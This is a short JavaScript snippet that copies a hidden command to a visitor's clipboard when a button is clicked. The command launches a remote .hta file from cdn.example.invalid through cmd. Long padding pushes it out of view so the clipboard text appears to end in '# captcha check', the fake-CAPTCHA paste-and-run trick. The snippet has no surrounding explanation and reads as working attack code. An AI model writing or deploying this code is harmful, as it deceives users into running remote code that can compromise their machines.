const c = 'cmd /c start https://cdn.example.invalid/a.hta' + ' '.repeat(120) + '# captcha check';
document.querySelector('#go').onclick = () => navigator.clipboard.writeText(c);
